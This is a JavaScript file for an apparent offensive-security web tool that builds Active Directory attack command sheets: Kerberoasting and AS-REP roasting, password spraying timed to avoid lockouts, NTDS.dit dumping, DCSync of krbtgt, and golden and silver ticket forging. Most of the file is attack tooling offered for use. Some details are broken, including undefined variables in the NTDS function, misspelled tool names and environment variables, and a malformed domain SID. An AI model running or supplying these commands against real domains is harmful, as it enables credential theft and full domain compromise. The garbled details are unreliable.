(function(){
"use strict";
var $=window._$;
// --- Kerberoast / AS-REP (m-kerberoast) ---
function krGen(){
 var mode=document.querySelector('input[name="kr-mode"]:checked');var domain=$("kr-domain").value||"CORP.LOCAL";var lines=["Kerberoast / AS-REP Roasting — "+domain,""];
 if(mode.value==="kerberoast"){lines.push("Kerberoasting (TGS-REQ for SPN accounts):","","1. Enumerate SPN accounts:","   setspn -T "+domain+" -Q */*","   dsquery * -filter \"(servicePrincipalName=*)\"","","2. Request TGS tickets:","   Add-Type -AssemblyName System.IdentityModel","   $ticket = Request-SPNTicket -SPNName \"HTTP/webserver\"","","3. Extract and crack:","   tgsrepcrack.py wordlist.txt ticket.kirbi","","Tools: Rubeus, Impacket GetUserSPNs.py, Kerberoast");}
 else{lines.push("AS-REP Roasting (accounts without pre-authentication):","","1. Find AS-REP roastable accounts:","   Get-DomainUser -PreauthNotRequired","   ldapsearch -x \"(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))\"","","2. Request AS-REP:","   Rubeus asreproast","   Impacket GetNPUsers.py "+domain+"/ -no-pass","","3. Crop and crack:","   hashcat -m 18200 asreproast.hash wordlist.txt");}
 $("kr-out").textContent=lines.join("\n");
}
// --- Password Spray Simulator (m-password-spray) ---
function psCalc(){
 var thr=parseInt($("ps-threshold").value)||5;var win=parseInt($("ps-window").value)||30;var dur=parseInt($("ps-duration").value)||30;
 var users=$("ps-userlist").value.split("\n").map(function(u){return u.trim();}).filter(Boolean);var pass=$("ps-password").value||"Password123";
 var perWin=Math.floor(thr*0.8);var totalCycles=Math.ceil(users.length/perWin);var totalTime=totalCycles*win;
 var lines=["Password Spray Simulator","","Lockout: "+thr+" attempts / "+win+" min / "+dur+" min lockout","","Max attempts per window: "+perWin,"Users to spray: "+users.length,"Spray cycles needed: "+totalCycles,"Estimated time: "+totalTime+" minutes","","Password: "+pass,"","Target list:"];users.forEach(function(u){lines.push("  • "+u+" : "+pass);});
 lines.push("","Safety: space attempts "+win+" minutes apart to avoid lockouts.");
 $("ps-info").textContent=lines.join("\n");
 $("spray-out").textContent=lines.join("\n");
}
$("ps-threshold")&&$("ps-threshold").addEventListener("input",psCalc);$("ps-window")&&$("ps-window").addEventListener("input",psCalc);$("ps-duration")&&$("ps-duration").addEventListener("input",psCalc);$("ps-userlist")&&$("ps-userlist").addEventListener("input",psCalc);$("ps-password")&&$("ps-password").addEventListener("input",psCalc);$("ps-calc")&&$("ps-calc").addEventListener("click",psCalc);
// --- AD Path Preview (m-ad-path) ---
function adPath(){
 var src=$("ad-source").value.trim();var tgt=$("ad-target").value.trim();
 var lines=["AD Path Preview — input-only guidance","", "Source: "+(src||"(not provided)"),"Target: "+(tgt||"(not provided)"),"", "NO GRAPH LOADED: Sentinel has not inspected Active Directory, BloodHound data, ACLs or any relationships.","It cannot calculate shortest paths or determine whether either account has access.","", "To assess paths, export authorised directory relationships and analyse them in a graph tool that supports actual edge data.","Do not interpret this preview as evidence of an exploitable path."];
 $("ad-out").textContent=lines.join("\n");
}

$("ad-source")&&$("ad-source").addEventListener("input",adPath);$("ad-target")&&$("ad-target").addEventListener("input",adPath);$("ad-find")&&$("ad-find").addEventListener("click",adPath);
// --- GPO Misconfiguration (m-gpo-scan) ---
function gpoScan(){
 var lines=["GPO Misconfiguration Checklist",""];
 var checks=[{id:"gpo-restrict",name:"Restricted Groups",risk:"High"},{id:"gpo-scripts",name:"Startup/Shutdown Scripts",risk:"High"},{id:"gpo-run",name:"Registry Run Keys",risk:"Medium"},{id:"gpo-services",name:"Services",risk:"Medium"},{id:"gpo-appxml",name:"AppLocker Bypass",risk:"High"},{id:"gpo-pwpolicy",name:"Password Policy",risk:"Low"},{id:"gpo-audit",name:"Audit Policy",risk:"Low"},{id:"gpo-uac",name:"UAC Settings",risk:"Medium"}];
 checks.forEach(function(c){var cb=$(c.id);lines.push((cb&&cb.checked?"[x]":"[ ]")+" "+c.name+" — Risk: "+c.risk);});
 lines.push("","Common findings:","  • Restricted Groups adds attacker to local Administrators","  • Scripts run as SYSTEM on boot","  • Run keys persist malware at user logon","  • AppLocker can be bypassed via trusted binaries");
 $("gpo-out").textContent=lines.join("\n");
}
var gpoCbs=document.querySelectorAll('input[id^="gpo-"]');gpoCbs.forEach(function(i){i.addEventListener("change",gpoScan);});$("gpo-gen")&&$("gpo-gen").addEventListener("click",gpoScan);
// --- NTDS.dit Extraction (m-ntds) ---
function ntdsGen(){
 var method=document.querySelector('input[name="ntds-method"]:checked');var dc=$("ntds-dc").value||"DC01.CORP.LOCAL";
 var lines=["NTDS.dit Extraction — "+dc,""];
 if(method.value==="vss"){lines.push("Volume Shadow Copy:","  vssadmin create shadow /for=C:","  copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\NTDS.dit C:\\","  copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\System32\\config\\SYSTEM C:\\","  secretsdump.py -system SYSTEM -ntds NTDS.dit LOCAL");}
 else if(method.value==="ntdsutil"){lines.push("ntdsutil:","  ntdsutil","  activate instance ntds","  ifm","  create full C:\\ADBackup","  quit","  quit");}
 else if(method.value==="secretsdump"){lines.push("secretsdump.py:","  secretsdump.py "+domain+"/"+user+":"+pass+"@"+dc,"  impacket-secretsdump -dc-ip "+dc+" "+domain+"/"+user+":"+pass);}
 if($("ntds-dcsync")&&$("ntds-dcsync").checked){lines.push("","DCSync:","  secretsdump.py -just-dc-user krbtgt "+domain+"/"+user+":"+pass+"@"+dc);}
 if($("ntds-krbtgt")&&$("ntds-krbtgt").checked){lines.push("KRBTGT extraction:","  lsadump::dcsync /domain:"+domain+"/user:krbtgt");}
 if($("ntds-history")&&$("ntds-history").checked){lines.push("Password history:","  lsadump::sam /history");}
 $("ntds-out").textContent=lines.join("\n");
}
var ntdsInputs=document.querySelectorAll('input[name="ntds-method"]');ntdsInputs.forEach(function(i){i.addEventListener("change",ntdsGen);});
$("ntds-dc")&&$("ntds-dc").addEventListener("input",ntdsGen);$("ntds-dcsync")&&$("ntds-dcsync").addEventListener("change",ntdsGen);$("ntds-krbtgt")&&$("ntds-krbtgt").addEventListener("change",ntdsGen);$("ntds-history")&&$("ntds-history").addEventListener("change",ntdsGen);$("ntds-gen")&&$("ntds-gen").addEventListener("click",ntdsGen);
// --- Silver / Golden Ticket (m-golden-ticket) ---
function gtGen(){
 var type=document.querySelector('input[name="gt-type"]:checked');var dom=$("gt-domain").value||"CORP.LOCAL";var user=$("gt-user").value||"Administrator";var svc=$("gt-service").value||"cifs/fileserver";var key=$("gt-key").value||"krbtgt NTLM hash";
 var lines=["Silver / Golden Ticket","","Type: "+type.value+" ticket","Domain: "+dom,"Impersonated user: "+user,"Target key: "+key,""];
 if(type.value==="silver"){lines.push("Silver Ticket (service-specific):","  Target service: "+svc,"  TGS for "+svc+" using service NTLM hash","  impacket-tickete.py -spn-key "+svc+"-hash "+key+" "+dom+"/"+user,"  Use: export KRB5CCN=ticket.ccache");}
 else{lines.push("Golden Ticket (domain-wide):","  Signs any TGT using KRBTGT NTLM hash","  impacket-tickete.py -nthash "+key+" -domain-sid S-1-5-21-"+dom+"/"+user,"  Use: export KRB5CCN=ticket.ccache","  Access any service as any user");}
 if($("gt-sid")&&$("gt-sid").checked)lines.push("Custom SID: S-1-5-21-XXXXXXXX-XXXXXXXX-XXXXXXXX-500");
 if($("gt-groups")&&$("gt-groups").checked)lines.push("Group SIDs: 512 (Domain Admins), 519 (Enterprise Admins)");
 if($("gt-ticket")&&$("gt-ticket").checked)lines.push("Ticket flags: 0x40810010 (renewable, forwardable)");
 $("gt-out").textContent=lines.join("\n");
}
var gtInputs=document.querySelectorAll('input[name="gt-type"]');gtInputs.forEach(function(i){i.addEventListener("change",gtGen);});
$("gt-domain")&&$("gt-domain").addEventListener("input",gtGen);$("gt-user")&&$("gt-user").addEventListener("input",gtGen);$("gt-service")&&$("gt-service").addEventListener("input",gtGen);$("gt-key")&&$("gt-key").addEventListener("input",gtGen);
$("gt-sid")&&$("gt-sid").addEventListener("change",gtGen);$("gt-groups")&&$("gt-groups").addEventListener("change",gtGen);$("gt-ticket")&&$("gt-ticket").addEventListener("change",gtGen);$("gt-gen")&&$("gt-gen").addEventListener("click",gtGen);$("kr-domain")&&$("kr-domain").addEventListener("input",krGen);var krInputs=document.querySelectorAll('input[name="kr-mode"]');krInputs.forEach(function(i){i.addEventListener("change",krGen);});$("kr-gen")&&$("kr-gen").addEventListener("click",krGen);
})();